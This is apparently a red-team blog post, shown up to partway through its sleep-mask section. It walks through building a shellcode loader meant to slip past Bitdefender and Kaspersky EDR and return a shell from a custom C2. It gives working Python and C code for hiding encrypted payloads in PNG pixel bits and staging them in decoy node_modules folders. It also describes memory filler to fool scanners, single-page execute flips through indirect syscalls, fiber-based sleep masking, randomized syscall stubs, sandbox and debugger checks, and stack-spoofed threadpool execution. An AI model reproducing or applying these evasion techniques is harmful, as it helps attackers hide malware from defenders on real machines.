---
title: "developing evasive loader and evading tow commercial EDR practically"
date: 2026-12-12 00:00:00 +0000
categories: [Red Team, tools]
tags: [tool, hardening, opsec, tools]
description: ""
toc: true
image:
  path: /assets/evaded.png
  alt: loader
---


# developing an evasive loader to bypass Bitdefender and KasperSky

  

after a long time we are back again with another Exciting Post. today in this blog post we will develop a shell code loader that is able to bypass Bitdefender and KasperSky EDRS and give us intractive shell using a simple custom c2. the reason i used custom c2 was because it wa a very bad pain to actually make shell codes like sliver c2 or cobalt evasive. they are just so much complicated and time-consumer for me. so i gaved up and created a simple c2 with beacon features 

  want to learn how to setup the caddy config? https://hamoon12345.github.io/posts/opsec-hardened-sliver-c2-infrastructure/

all of the tools and source codes are available here: https://github.com/hamoon12345/Evasive-Loader/
  

# architecture

  

so first of all we will need to create an architecture for our loader. because a shell code loader that is able to evade edrs can be quite difficult to maintain and develop. thanks god that we already have a foundation and prototype cause without it. it will be painful to code everything from zero. so we will be using https://github.com/hamoon12345/loaders/blob/main/threadless.c as our prototype and we will develop it and add features to it until we are able to fully achieve our objectives. 

TIP: you can also check out https://hamoon12345.github.io/posts/Loaders-on-Steroids/ for extra info


## the plan

we will create a comprehensive step by step plan for developing this loader. in each pillar we will develop and add each features and make sure that everything is good. we will not continue to next pillar until we are 100% sure that the features we added to the loader in the pillar wont trigger any detection


## Pillars


***Pillar 1 — Steganography: PNG Pixel LSB***
The payload lives in the pixel LSBs of a small set of PNGs, decoded through stbi_load. The loader does not parse PNG structure beyond what the decoder hands it — it reads a 16-byte header from the first bits of each carrier, then seg_len * 8 payload bits, packed MSB-first.

Split the encrypted blob into N segments at the build side.

Each segment goes into one carrier PNG: <base>.png for index 0, <base>_1.png .. <base>_<N-1>.png for the rest. Every carrier carries its own seg_idx, total_segs, and seg_len in a 16-byte LSB1 header at bit offset 0.

The loader reassembles segments in index order, all-or-nothing. Missing carrier, index mismatch, or total mismatch rolls the buffer back and fails the set.

Path and format strings are XOR-encrypted at file scope. Carrier search runs CWD first, then ten node_modules decoy roots against four base names.


Entropy Mitigation

The detection vector is not chunk entropy — it is the LSB plane's statistics. The ciphertext occupies exactly 1 bit per pixel byte; the top 7 bits are untouched image data, so whole-file and whole-chunk entropy look like the carrier.

    Fill fraction is the primary mitigation. 25% per carrier operating point, 50% ceiling. Low fill keeps chi-square, RS, and SPA analysis from resolving the embedded signal.

    Carrier choice. Textured photographic carriers — foliage, fabric, concrete — have LSB planes that already look random. Flat gradients and synthetic imagery do not.

    Fragmentation. N carriers at low fill are statistically invisible; one carrier at 100% is a textbook RS hit. Cap 256 segments.

    Bit order. MSB-first packing differs from OpenStego and Steghide, defeating signature-matched extractors.

The embedded blob is the existing pipeline: 108-byte header, double AES-128-CBC wrapped in LCG-XOR. The "never AES" rule from the IDAT spec does not apply here — LSB spreads the ciphertext across the image, so AES does not create a contiguous high-entropy region to trip a scanner.


***Pillar 2 — Memory Staging: Large Region + Custom Filler:***


    Allocate a large PAGE_READWRITE region (factor of 1024–2048× payload size, aligned to 0x1000).

    Do not fill with RtlGenRandom output. Instead, fill the region with structured, low-entropy decoy data that resembles legitimate application buffers. For example:

        A repeating pattern of 0x00 with occasional plausible pointer values (e.g., addresses within kernel32.dll’s range).

        A fake “configuration” blob with magic values and length fields.

        A sequence of UTF-16 strings that look like localization data.

    Place the encrypted shellcode at a random offset within this filler. The loader stores the offset in a register or a small, separately obfuscated metadata page.

    Keep the entire region PAGE_READWRITE during the sleep mask phase. Only flip the single 4KB page containing the shellcode entry point to PAGE_EXECUTE_READ immediately before execution (see Pillar 6).

***Pillar 3: Sleep Mask — Fiber-Based (Cronos-Style) with Heap Obfuscation:***

Implementation Plan:

    Primary Sleep Mask: Fiber Switch

        ConvertThreadToFiber(NULL) → CreateFiber(encrypt_routine) → SwitchToFiber.

        The encrypt_routine runs on the fiber stack, encrypts the entire large RW region (including the filler and the shellcode), flips the region to PAGE_READONLY (to prevent writes during sleep), and switches back to a wait state.

        After the randomized sleep duration, a second fiber switch runs the decrypt_routine, which restores the region to PAGE_READWRITE and decrypts the shellcode.
     Secondary Layer: Heap Obfuscation

        Before entering the sleep mask, encrypt the loader’s own data structures: the ObfKey, the decrypted buffer pointer, and any metadata about the payload location.

        Store the encryption key for the heap in a register (e.g., r15) that is preserved across the fiber switch, not in memory.

        On wake, decrypt the heap immediately.

    Randomized Sleep Duration

        Use rand_range(3000, 8000) ms, seeded with RDTSC (not time()). This breaks the fixed-interval timeline signature.


***Pillar 4 — Syscall Layer (Service Layer):***

Implementation Plan:

    Tiered SSN Resolution (Customized Order):

        Tier 1: Tartarus’ Gate first. The public writeups usually put Halo’s Gate first. Reverse the order. Tartarus’ Gate handles more hook types (jmp vs. call) and is more robust against partial hooking. If Tartarus fails, fall back to Halo’s Gate.


    Gadget Pool with Randomized Selection:

        Walk the ntdll .text section at startup. Index every 0F 05 C3 sequence (there are typically 50+).

        On each syscall, select a gadget using RDTSC & (pool_size - 1). This ensures the same SSN uses a different gadget each time.

    Polymorphic Stub Encoding:

        Do not emit the canonical 4C 8B D1 (mov r10, rcx). Randomly choose between:

            4C 8B D1

            49 89 CA

            51 41 52 (push rcx; pop r10)

        Randomize the NOP sled length (0–5 bytes) before the jmp to the gadget.

        This makes every stub byte-unique per build and per run.


***Pillar 5 — Anti-Emulation Chain:***

Anti-Emulation Chain (3+ independent layers):

    CPUID Hypervisor Brand String Check (Syscall-Free):

        Execute CPUID leaf 0x40000000. Read the 12-byte hypervisor brand string.
      RDTSC Timing Delta (Syscall-Free, Highly Sensitive):

        Measure __rdtsc() before and after a VirtualAlloc + memset of a small buffer. On bare metal, this is ~10k cycles. Under emulation, it is orders of magnitude higher.

        Threshold: bail if delta > 500,000 cycles. This is aggressive and will catch most emulators.

    NtQueryInformationProcess for Debug Port (Syscall-Based):

        Use your indirect syscall stub to call NtQueryInformationProcess with ProcessDebugPort (class 7).

        If the returned port is non-zero, a debugger is attached. Bail.

        Do this via the indirect stub, not via the hooked kernel32!IsDebuggerPresent. This avoids user-mode hook telemetry.

    Hardware Resource Correlation (Syscall-Based):

        Call NtQuerySystemInformation (SystemBasicInformation) to get NumberOfProcessors.

        Call NtQuerySystemInformation (SystemPerformanceInformation) to get total physical pages.

        Bail if NumberOfProcessors < 2 OR total RAM < 2GB. Most sandboxes are single-core with low RAM.


 ***Pillar 6: Threadless Execution Hardening — Customized Threadpool and Stack:***


Implementation Plan:

    Never W+X (Non-Negotiable):

        Allocate the large region as PAGE_READWRITE.

        Write the encrypted payload into the random offset.

        Run the fiber sleep mask (which encrypts the entire region).

        On wake, decrypt in place (region is still PAGE_READWRITE).

        Use NtProtectVirtualMemory (via the indirect stub) to flip only the 4KB page containing the shellcode entry point to PAGE_EXECUTE_READ.

        Submit the work item.

    Custom Threadpool with Module Binding:

        CreateThreadpool() → InitializeThreadpoolEnvironment().

        SetThreadpoolCallbackLibrary(env, hModule) where hModule is a legitimate loaded module (e.g., kernel32.dll). This makes the pool’s lifetime and ownership appear tied to that module.

        SetThreadpoolCallbackPriority(env, TP_CALLBACK_PRIORITY_HIGH) — dispatches sooner, reducing the “queue delay” heuristic.

        CreateThreadpoolWork(work_callback, remote, env).

    Customized Call Stack Spoofing

```
deploy()
 │
 ├─[1] Anti-Emulation Chain (Pillar 5)
 │     CPUID → RDTSC → NtQIP → NtQSI
 │     └─ fail any → return 0 silently
 │
 ├─[2] PNG IDAT Carrier (Pillar 1)
 │     parse chunks → per-seg decrypt → reassemble blob
 │     └─ missing/corrupt → return 0 silently
 │
 ├─[3] Decryption Pipeline
 │     LCG-XOR → AES-128-CBC (k2) → LCG-XOR → AES-128-CBC (k1) → LCG-XOR
 │     └─ fail → return 0 silently
 │
 ├─[4] Memory Staging (Pillar 2)
 │     alloc 1024–2048× RW → structured filler → random offset
 │     write **ciphertext** payload (not plaintext)
 │
 ├─[5] Sleep Mask (Pillar 3)
 │     encrypt ObfKey/pointers/offset → r15
 │     ConvertThreadToFiber → CreateFiber(encrypt) → SwitchToFiber
 │       encrypt entire region → PAGE_READONLY → SleepEx(rand)
 │       decrypt region → PAGE_READWRITE → r15 clear
 │
 ├─[6] Final Protection Flip (Pillar 6)
 │     NtProtectVirtualMemory(entry page only → PAGE_EXECUTE_READ)
 │     register synthetic .pdata (RtlAddFunctionTable + fake UNWIND_INFO)
 │
 ├─[7] Threadless Execution (Pillar 6)
 │     CreateThreadpool() + SetThreadpoolCallbackLibrary(kernel32)
 │     SetThreadpoolCallbackPriority(HIGH)
 │     CreateThreadpoolWork(work_callback, remote, env)
 │     SubmitThreadpoolWork(work)
 │       → work_callback: stack spoof (jmp rbx in kernel32) → payload()
 │
 └─[8] Keep-Alive
       shaped background thread (randomized long tick, host-mimicking work)
```

***Pillar7 Extra hardening***

after all of the 6 pillars are done we will be needing an extra hardening too. as i was analyzing the LSB method for stego there was a problem .we cannot use  big shellcodes like more than 10 MB in this method. so we will be needing to make the first shell code that is hidden in the carrier to act as an stager. after it got loaded it will load another shell code in the CWD decrypt it and fully load it. the last shell code will be our main shell code that we are going to use. of course we can do it directly but in cases where we have large shell codes we will be needing to actually implement this. in our case because im using an customized c2 the beacon will not be that large so we are able to actually execute it directly. but for the sake of the writeup i will use the stager part to run it cause its more fun!


***function rename and obfuscation***: at the end of this pillar we will attempt to obfuscate and eliminate any suspicious function names or strings to evade the classic signature detection 


## quick note on env vars :

-   `LOADER_ANTIEMU_FORCE_FAIL_CPUID` — in check_cpuid_brand, forces return 0 (fail check 1)
    
-   `LOADER_ANTIEMU_SKIP_CPUID` — skips check 1 (returns pass)
    
-   `LOADER_ANTIEMU_FORCE_FAIL_RDTSC` — forces fail check 2
    
-   `LOADER_ANTIEMU_SKIP_RDTSC` — skip check 2
    
-   `LOADER_ANTIEMU_RDTSC_THRESHOLD` — sets threshold cycles (default 500000)
    
-   `LOADER_ANTIEMU_FORCE_FAIL_DEBUGPORT` — forces fail check 3
    
-   `LOADER_ANTIEMU_SKIP_DEBUGPORT` — skip check 3
    
-   `LOADER_ANTIEMU_FORCE_FAIL_HWRES` — forces fail check 4
    
-   `LOADER_ANTIEMU_SKIP_HWRES` — skip check 4
    
-   `LOADER_ANTIEMU_DISABLE` — disables entire chain (both phases)
    
-   `LOADER_PILLAR4_STOP_AFTER_TEST` — stop-after value (0=after PEB find, 1=after SSN resolve, 2=after gadget pool, 3=stub bytes print, 4=stub call test)
    
-   `LOADER_PILLAR4_PAUSE_MS` — pause ms for T4 debug test
    
-   `LOADER_NO_SELF_ERASE` — free_stub_secure skips random overwrite
    
-   `LOADER_NO_PDATA` — register_fake_pdata returns early
    
-   `LOADER_NO_STACK_SPOOF` — work_callback skips stack spoof, direct call
    
-   `LOADER_NO_KEEPALIVE` — keepalive_loop returns immediately
    
-   `LOADER_KEEPALIVE_SECONDS` — max seconds for keepalive then exit loop
    
-   `LOADER_R15_TEST` — r15 test in main
    
-   `LOADER_SLEEPMASK` — "0" disables main sleep mask
    
-   `LOADER_MINI_MASK` — "0" disables mini mask
    
-   `LOADER_FIBER_MASK` — "0" disables fiber mask (falls to sleep_masked)
    
-   `LOADER_DWELL_MS` — dwell ms for main sleep
    
-   `LOADER_INSPECT_MS` — sleep at inspection point B and C
    
-   `LOADER_PAUSE_BEFORE_EXEC_MS` — sleep before exec


# getting our hands dirty 


so lets start the pillar one the steganography.  To hide a bit of information (0 or 1) within an image, the LSB of the pixel value is modified to match the bit of the hidden message. This slight change is often imperceptible to human observers. check out this https://github.com/arsalanjabbari/Image-Steganography-LSB for more info

## Why steganography at all

If the payload sits on disk as a `.bin`, `.dat`, or PE overlay, every static scanner sees it. YARA rules ( might be funny but behind every edr a big collection of yara rules sits ) look for PE headers in odd places, entropy scanners flag contiguous high-entropy blobs, and AV products that upload suspicious files to cloud sandboxes treat "mystery binary in a dropped folder" as a near-automatic hit.

Encryption alone doesn't fix this. A 2 MB blob of AES output is still 2 MB of high-entropy data sitting in an obviously suspicious location. Some products (Defender specifically) will quarantine or upload files purely based on "high entropy, no known format, > 100 KB" without ever executing them.

Steganography is the cheapest way to defeat that class of detection. If the payload lives inside pixel data of a JPEG or PNG that a user could plausibly have downloaded, the file no longer looks like a payload. It looks like a photo. It has valid image headers, it renders correctly in any viewer, and — critically — its file-level entropy is that of a photograph, not of ciphertext.

The tradeoff is capacity. LSB stego in an RGB PNG can carry roughly _pixels × 3 / 8_ bytes. A 1000×1000 image holds about 375 KB. A 4000×3000 photo holds about 4.5 MB. That's enough for a stager or a small beacon, but not enough for a 20 MB Sliver shellcode in one carrier. We solve that with fragmentation — more on that later.

## the LSB1 carrier format

We use a simple per-carrier header, carried in the first 128 pixel bytes (the first 128 LSBs of the R/G/B channel stream):

```
Offset  Size  Field
------  ----  -------------------------------------------
0       4     Magic: "LSB1"
4       4     Segment index (big-endian, 0-based)
8       4     Total segment count (big-endian)
12      4     Segment length in bytes (big-endian)
16      N     Segment payload bytes
```

The total per-carrier capacity is `(width × height × 3) / 8 - 16` bytes. For multi-carrier delivery, we split the payload across N carriers as `<base>.png`, `<base>_1.png`, …, `<base>_<N-1>.png`, where `<base>` is either `carrier`, `image`, `payload`, or `data` — the loader tries all four in order.

The header is written **first**, always at pixel bit 0. This means the loader can inspect 16 bytes per carrier without walking the entire image, decide whether the carrier is part of a known payload set, and skip it if the magic doesn't match. Carrier identification is O(1) per image, not O(image size).

## The build side — `embed_lsb.py`

The encoder takes the encrypted blob (output of our Builder, which produces the 108-byte-header pipeline described in the link provided in into) and one or more cover PNGs. It splits the blob proportionally across the carriers' available capacity, writes each segment with its own header, and then **verifies** by reading back what was just written.

```python
def _embed_one(cover: Path, out: Path, segment: bytes,
               seg_idx: int, total_segs: int) -> None:
    with Image.open(cover) as img:
        img.load()
        arr = np.array(img)

    body = MAGIC + struct.pack(">III", seg_idx, total_segs, len(segment)) + segment
    bits = np.unpackbits(np.frombuffer(body, dtype=np.uint8))

    flat = np.ascontiguousarray(arr[:, :, :3]).reshape(-1).copy()
    if bits.size > flat.size:
        raise ValueError(f"{cover}: payload does not fit")

    lsb = flat[: bits.size] & 1
    need = bits != lsb
    idx = np.nonzero(need)[0]
    if idx.size:
        rng = np.random.default_rng()
        delta = rng.choice(np.array([-1, 1], dtype=np.int16), size=idx.size)
        vals = flat[idx].astype(np.int16) + delta
        vals = np.clip(vals, 0, 255).astype(np.uint8)
        stuck = (vals & 1) != bits[idx]
        if np.any(stuck):
            vals[stuck] = (flat[idx[stuck]] ^ 1).astype(np.uint8)
        flat[idx] = vals

    arr[:, :, :3] = flat.reshape(arr.shape[0], arr.shape[1], 3)
    Image.fromarray(arr).save(out, format="PNG")
```

The critical detail is the **matching-based** embedding rather than replacement. When the target bit differs from the current LSB, we randomly add or subtract 1 from the pixel value instead of forcing the LSB to the target bit. This preserves the local pixel histogram — the pixel counts at 127 and 128 stay approximately equal, rather than growing one and shrinking the other. LSB _replacement_ creates a measurable distortion in the pixel-value histogram that detection tools like `stegdetect` and chi-square-based analyzers will flag immediately. Matching keeps the histogram within natural noise bounds.

The random delta uses `np.random.default_rng()` which draws from OS entropy by default. Every embed run produces a different byte-for-byte output even for the same input, which is useful for defeating hash-based signatures on the carrier files themselves.

We also handle the "stuck" case where adding +1 to a pixel at value 255 or -1 at 0 would clip. When that happens, we fall back to pure LSB replacement for those pixels (`vals[stuck] = flat[idx[stuck]] ^ 1`). The number of stuck pixels is negligible for photographic carriers.

After writing, the script runs `_verify_one` on the output — re-reads the header, re-extracts the segment, and compares against the original bytes. If anything mismatch, it aborts the whole operation. This catches the entire class of bugs that produce "corrupt payload after LSB decode" without ever touching the loader.

## The loader side — pixel extraction

On the target, the loader reads each carrier via `stbi_load` (stb_image, single-file, PNG-only build). We pass it `req_comp=3` so we get a normalized RGB byte stream regardless of the source PNG's actual channel layout — this handles RGBA sources transparently, which the encoder naturally supports.

The extraction is the inverse of the encoder:

```c
static int load_one_carrier(const char *path,
                            unsigned char **out_segment, size_t *out_segment_len,
                            uint32_t *out_seg_idx, uint32_t *out_total_segs) {
    int w, h, comp;
    unsigned char *pixels = stbi_load(path, &w, &h, &comp, 3);
    if (!pixels) return 0;

    size_t n = (size_t)w * (size_t)h * 3;
    if (n < LSB_HEADER_BITS) { stbi_image_free(pixels); return 0; }

    unsigned char hdr[16];
    memset(hdr, 0, sizeof(hdr));
    for (size_t i = 0; i < 128; i++) {
        hdr[i / 8] = (unsigned char)((hdr[i / 8] << 1) | (pixels[i] & 1));
    }
    if (memcmp(hdr, "LSB1", 4) != 0) { stbi_image_free(pixels); return 0; }

    uint32_t seg_idx    = ((uint32_t)hdr[4]  << 24) | ((uint32_t)hdr[5]  << 16)
                        | ((uint32_t)hdr[6]  <<  8) |  (uint32_t)hdr[7];
    uint32_t total_segs = ((uint32_t)hdr[8]  << 24) | ((uint32_t)hdr[9]  << 16)
                        | ((uint32_t)hdr[10] <<  8) |  (uint32_t)hdr[11];
    uint32_t seg_len    = ((uint32_t)hdr[12] << 24) | ((uint32_t)hdr[13] << 16)
                        | ((uint32_t)hdr[14] <<  8) |  (uint32_t)hdr[15];

    if (128 + (size_t)seg_len * 8 > n) { stbi_image_free(pixels); return 0; }

    unsigned char *seg = malloc(seg_len);
    memset(seg, 0, seg_len);
    for (size_t i = 0; i < (size_t)seg_len * 8; i++) {
        seg[i / 8] = (unsigned char)((seg[i / 8] << 1) | (pixels[128 + i] & 1));
    }

    stbi_image_free(pixels);
    *out_segment     = seg;
    *out_segment_len = seg_len;
    *out_seg_idx     = seg_idx;
    *out_total_segs  = total_segs;
    return 1;
}
```

**Header rejection is silent and total.** If the magic doesn't match, or the length check fails, we return 0 and free nothing. The caller treats that carrier as "not part of our payload set" and tries the next candidate
**`stbi_load` is the loader's entire PNG parser.** The loader does not know or care about IHDR, IDAT chunks, compression, filters, or palette layouts — stb_image handles all of it. This keeps the loader binary small

## Multi-carrier reassembly

The top-level carrier loader walks a list of staging directories, trying four base names in order:

```c
static int collect_staged_payload(ByteBuf *out) {
    char root[MAX_PATH];
    GetCurrentDirectoryA(MAX_PATH, root);

    /* Try CWD first */
    if (collect_from_dir(root, "carrier", out)) return 1;

    /* Then ten node_modules decoy roots */
    static const char *STAGING_PATHS[] = {
        "commander\\lib", "@types\\validator\\lib", "is-typed-array\\test",
        "is-callable\\test", "define-properties\\.github",
        "body-parser\\lib\\types", "acorn-import-attributes\\lib",
        "@koromix\\koffi-win32-x64\\win32_x64", "shebang-regex",
        "optionator\\lib",
    };
    static const char *BASES[] = { "carrier", "image", "payload", "data", NULL };

    for (size_t i = 0; i < 10; i++) {
        for (int k = 0; BASES[k]; k++) {
            char target[MAX_PATH + 512];
            snprintf(target, sizeof(target), "%s\\node_modules\\%s", root, STAGING_PATHS[i]);
            if (collect_from_dir(target, BASES[k], out)) return 1;
        }
    }
    return 0;
}
```

`collect_from_dir` is **all-or-nothing**: it appends segment 0, then 1..N-1 in order, and if any segment is missing or its `seg_idx`/`total_segs` don't match what segment 0 declared, it rolls the buffer back to its previous length. The caller never sees a partial payload — either the entire set resolved, or the buffer is untouched and the loader continues searching.

```bash
Builder.exe payload.bin asset.bin 0
python embed_lsb.py asset.bin cover1.png cover2.png cover3.png
```

# # Pillar 2 — Memory Staging: Large Region + Custom Filler

## The problem

Pillar 1 ended with a clean, decrypted payload in our hands. Pillar 3 will encrypt that payload during sleep. Pillar 6 will execute it from a threadless callback. Between those two moments there is a window of a few hundred milliseconds to a few seconds where the payload exists in memory as **plaintext, executable-adjacent bytes**. That window is where memory scanners strike.

The naive staging pattern looks like this:

```c
PVOID p = VirtualAlloc(NULL, payload_len, MEM_COMMIT, PAGE_READWRITE);
memcpy(p, payload, payload_len);
```

CrowdStrike, SentinelOne, Elastic, Bitdefender — all of them walk the private-committed regions of every process on a schedule ranging from 15 seconds to 5 minutes. When they find a page that contains:

-   A contiguous region of high entropy 
    
-   No file backing (private commit)
    
-   A size that doesn't match any known loader
    
-   Text that decodes to PE headers or known shellcode patterns


 ## Design principles
 
**Never allocate at payload size.** A region that is exactly payload-sized, or payload-size-rounded-to-page, is a signature. Real application buffers are usually one of: much smaller (a single allocation of a header, or a small struct), much larger (a file read buffer, a heap arena, a JIT region), or scattered across many small allocations.

**2. Never fill with random data.** Random fill is high-entropy fill. It's the same signature as the ciphertext itself. RtlGenRandom output is worse than nothing because it makes the region look like one big high-entropy blob from byte 0

**Only the entry page executes.** Marking the whole region RX, or flipping the whole region between RW and RX, is a behavioral signature. Executable pages that are larger than a few pages are almost always either JIT regions (which have their own signatures: frequent writes, frequent flips) or loaders. We flip exactly one page — the one containing the entry point — and only at the last possible moment.

## Allocation size and offset

### Region size

```
region_size = clamp(payload_size × (1024..2048), payload_size + 0x1000, 64 MB)
region_size = round_up(region_size, 0x1000)
```

The multiplier is big — a 4 KB payload allocates 4–8 MB of memory. The minimum size is `payload_size + 0x1000` (in case the multiplier underflows). The maximum is 64 MB so we don't try to allocate a huge amount for a large payload.

The multiplier is chosen randomly every run. Two executions of the same loader produce regions of different sizes. A defender cannot write a rule that says "flag any process with a 4 MB allocation" because the size changes each time.

### Payload placement

the payload goes at a random 4 KB-aligned offset:

```c
SIZE_T max_offset_pages = (region_size - total_len) / 0x1000;
SIZE_T offset_pages     = max_offset_pages ? rand_range(0, (int)max_offset_pages) : 0;
SIZE_T offset           = offset_pages * 0x1000;
```

The offset is stored only in the loader's stack frame until the sleep mask encrypts it (Pillar 3).

## The three filler strategies

Before the payload is copied in, the region is filled with fake data. The filler does two things:

1.  It spreads the payload's entropy out, so no single big block looks suspicious.
    
2.  It makes the region _look like_ something else — a config blob, a string table, a partially-filled data structure.
    

We use three filler patterns and mix them in 4 KB chunks. Each chunk gets a random pattern, chosen by the same small LCG that seeds everything else in the region. That means one region has a mix of three looks, and the mix changes every run.


### Pattern 1 — zeros with fake pointers scattered in them

```c
static void fill_nullrun_pointers(unsigned char *buf, size_t len,
                                  uintptr_t k32_base, uint32_t seed) {
    memset(buf, 0, len);
    if (len < 8) return;
    size_t n_ptrs = len / 128;
    if (n_ptrs == 0) n_ptrs = 1;
    uint32_t s = seed;
    for (size_t i = 0; i < n_ptrs; i++) {
        s = s * 1664525u + 1013904223u;
        size_t pos = (s % (len - 8)) & ~7ULL;
        s = s * 1664525u + 1013904223u;
        uint64_t ptr = (uint64_t)k32_base + (s % 0x100000ULL);
        memcpy(buf + pos, &ptr, 8);
    }
}
```

The buffer starts as all zeros. Every ~128 bytes, an 8-byte value is written. That value is a pointer — an address inside the loaded `kernel32.dll` image plus a random offset. The pointer is fake (it doesn't point at anything useful), but it _looks_ like a real pointer to a scanner that asks "does this memory contain pointers into known modules?"

### Pattern 2 — fake configuration blob

```c
static void fill_config_blob(unsigned char *buf, size_t len,
                             uint32_t magic, uint32_t seed) {
    memset(buf, 0, len);
    uint32_t s = seed;
    size_t off = 0;
    while (off + 16 <= len) {
        memcpy(buf + off, &magic, 4);       off += 4;
        uint32_t version = 0x00010000u;
        memcpy(buf + off, &version, 4);     off += 4;
        s = s * 1664525u + 1013904223u;
        uint32_t count = 1 + (s % 4);
        memcpy(buf + off, &count, 4);       off += 4;
        uint32_t reserved = 0;
        memcpy(buf + off, &reserved, 4);    off += 4;
        // ...then `count` records, each with a 2-byte ID, 2-byte length,
        //    and `length` bytes of low-entropy pseudo-random data
    }
}
```

This filler writes a repeating structure that looks like an on-disk config file:



[magic][version][count][reserved][records...]

-   `magic` — 4 random bytes chosen per region
    
-   `version` — `0x00010000`, which is the common Windows "1.0" version format
    
-   `count` — 1 to 4, chosen by the LCG
    
-   `reserved` — zeros
    
-   `records` — small data blocks with IDs and lengths

### Pattern 3 — fake UTF-16 string table

```c
static const wchar_t *DECOY_STRINGS[] = {
    L"Configuration", L"Initialization", L"ModuleInfo",  L"Locale",
    L"Resources",     L"Settings",       L"LocaleName",  L"UserData",
    L"Preferences",   L"Environment",
};

static void fill_utf16_strings(unsigned char *buf, size_t len, uint32_t seed) {
    memset(buf, 0, len);
    uint32_t s = seed;
    size_t off = 0;
    while (off + 4 <= len) {
        s = s * 1664525u + 1013904223u;
        const wchar_t *str = DECOY_STRINGS[s % DECOY_STRINGS_COUNT];
        size_t slen = wcslen(str);
        size_t bytes = slen * 2 + 2;
        if (off + 4 + bytes > len) break;
        uint32_t stored_len = (uint32_t)(slen * 2);
        memcpy(buf + off, &stored_len, 4); off += 4;
        memcpy(buf + off, str, bytes);     off += bytes;
    }
}
```

This filler writes a repeating list of UTF-16 strings, each prefixed by its length. The strings are boring, generic Windows-looking words — `Configuration`, `Locale`, `Resources`

### Mixing the three

```c
static void fill_mixed_decoy(unsigned char *region, size_t region_size,
                             uintptr_t k32_base, uint32_t magic, uint32_t seed) {
    const size_t CHUNK = 4096;
    uint32_t s = seed;
    for (size_t off = 0; off < region_size; off += CHUNK) {
        size_t clen = min(CHUNK, region_size - off);
        s = s * 1664525u + 1013904223u;
        int kind = (int)(s % 3);
        unsigned char *dst = region + off;
        if (kind == 0)      fill_nullrun_pointers(dst, clen, k32_base, seed + off);
        else if (kind == 1) fill_config_blob(dst, clen, magic, seed + off);
        else                fill_utf16_strings(dst, clen, seed + off);
    }
}
```

After the filler is written, the encrypted payload is copied to the random offset:

```c
memcpy((unsigned char *)region + offset, encrypted, total_len);
```

The `encrypted` bytes come from `obfuscate()` (Pillar 3), which XORs the payload with a key. The payload's _content_ is hidden, but its _size and format_ stay the same.

Now the region looks like this:

-   About 1000–2000× larger than the payload
    
-   Filled with three kinds of normal-looking data
    
-   The payload is one small block somewhere in the middle


## The one-page flip

At the end of the pipeline — after Pillar 3's sleep and before Pillar 6's execution — we flip only the pages that contain the payload entry point from read/write to read/execute:

```c
static int flip_pages_rx(void *addr, size_t len) {
    uintptr_t base = (uintptr_t)addr & ~0xFFFULL;
    uintptr_t end  = ((uintptr_t)addr + len + 0xFFF) & ~0xFFFULL;
    SIZE_T protect_len = end - base;
    if (protect_len == 0) return 0;

    PVOID  base_v = (PVOID)base;
    SIZE_T size_v = protect_len;
    ULONG  old    = 0;
    NTSTATUS st   = protect_syscall(GetCurrentProcess(), &base_v, &size_v,
                                    PAGE_EXECUTE_READ, &old);
    return st == 0;
}
```

A 4 KB payload flips 1 page. A 100 KB payload flips about 25 pages. Everything else stays read/write and stays filler.


# Pillar 3 — Sleep Mask: Encrypting the Payload While It Waits


The payload is in memory. Pillar 2 got it there. It's not running yet — it's waiting. Maybe it's waiting for a check-in interval. Maybe the loader wants to space out its activity. Maybe the C2 wants to run commands on a schedule that looks like normal user behavior.

The problem is this: **every second the payload sits there in plain view is a second a memory scanner can walk by and take a picture.**

The naive fix everyone tries first is `Sleep(60000)`. Wait a minute and hope nobody notices. This fails because memory scanners poll on their own schedules, and those schedules are usually faster than a minute.

A 60 second sleep doesn't dodge them — it just delays getting caught


Encrypt it. Put the key somewhere the scanner can't easily read. Sleep. When it's time to wake up, decrypt it and continue like nothing happened.

That's the whole idea of a sleep mask. Pillar 3 is all about that

If you search for "sleep mask implementation," you'll find four common designs. They all solve the same basic problem, but they each have a weakness that modern security products look for.

**Design 1 — suspend the thread.** The loader spawns a thread, runs the payload on it, and calls `NtSuspendThread` before sleeping. The idea is that a suspended thread looks less suspicious than an idle one. The problem is that thread suspension generates kernel events. Any product that watches thread state can see "this thread was suspended by something other than the scheduler," which is a rare thing and easy to flag.

**Design 2 — timer queues (Ekko).** Create a timer, encrypt the payload in the timer callback, sleep, then decrypt. This is clever, but `CreateTimerQueueTimer` is a specific syscall with a specific pattern that ETW logs track. If a product sees a timer created and used only to encrypt/decrypt memory, it knows what that means.

**Design 3 — APC delivery (Foliage).** Queue a user-mode APC to run the encrypt, then sleep, then decrypt. APCs are slightly harder to spot than timer queues, but ETW has an APC event that tells you exactly when an APC was delivered and to what thread. A scanner watching that event sees "user-mode APC delivered during idle time," which is another known loader pattern.

**Design 4 — fiber switch (Cronos-style).** This is the one we use. Fibers are a user-mode construct. The kernel doesn't know they exist. There is no timer, no APC, no thread suspension. When you call `SwitchToFiber`, Windows saves the current register state on the current fiber's stack and loads the register state of the target fiber. That's it. No syscall. No callback. No event.

From the kernel's point of view, the thread is just... running. Doing whatever it was doing. It has no way to tell that the code running on it changed, because the code _didn't_ change — the same thread is doing everything. Only the stack pointer and register state moved.

## How the fiber switch works

1.  `ConvertThreadToFiber(NULL)` — turns the current thread into a fiber so the loader can switch away from it later. From this point on, `GetCurrentFiber()` returns a valid handle.
    
2.  `CreateFiber(0, encrypt_routine, &job)` — creates a second fiber that will run our encrypt function when we switch to it.
    
3.  `CreateFiber(0, decrypt_routine, &job)` — creates a third fiber for decryption.
    

Now we have three fibers: the main one (which is our loader's normal execution), the encrypt fiber, and the decrypt fiber. Each has its own stack and its own register state.

4.  `SwitchToFiber(enc_fiber)` — the loader stops executing. Windows switches the CPU to the encrypt fiber's stack and starts running `encrypt_routine`.
    

Inside `encrypt_routine`:

```c
RC4_CTX ctx;
rc4_init(&ctx, job->rc4_key, 16);
rc4_crypt(&ctx, job->region, job->len);
FlushInstructionCache(GetCurrentProcess(), job->region, job->len);

PVOID  base = job->region;
SIZE_T sz   = job->len;
ULONG  old  = 0;
NTSTATUS st = protect_syscall(GetCurrentProcess(), &base, &sz, PAGE_READONLY, &old);

SwitchToFiber(job->return_fiber);
```

It encrypts the entire region with RC4, flips the page permissions from RW to RO, and switches back to the main fiber.

We flip to RO because it prevents accidental writes while the region is encrypted. It also means a scanner trying to walk the region can't modify it (not that a scanner would, but it's a nice property). The flip back to RW happens on the decrypt path.

5.  Back in the main thread, `Sleep(dwell_ms)` runs. This is a normal sleep. But the region is now encrypted, so a scanner walking by sees RC4 ciphertext, not the payload.
    
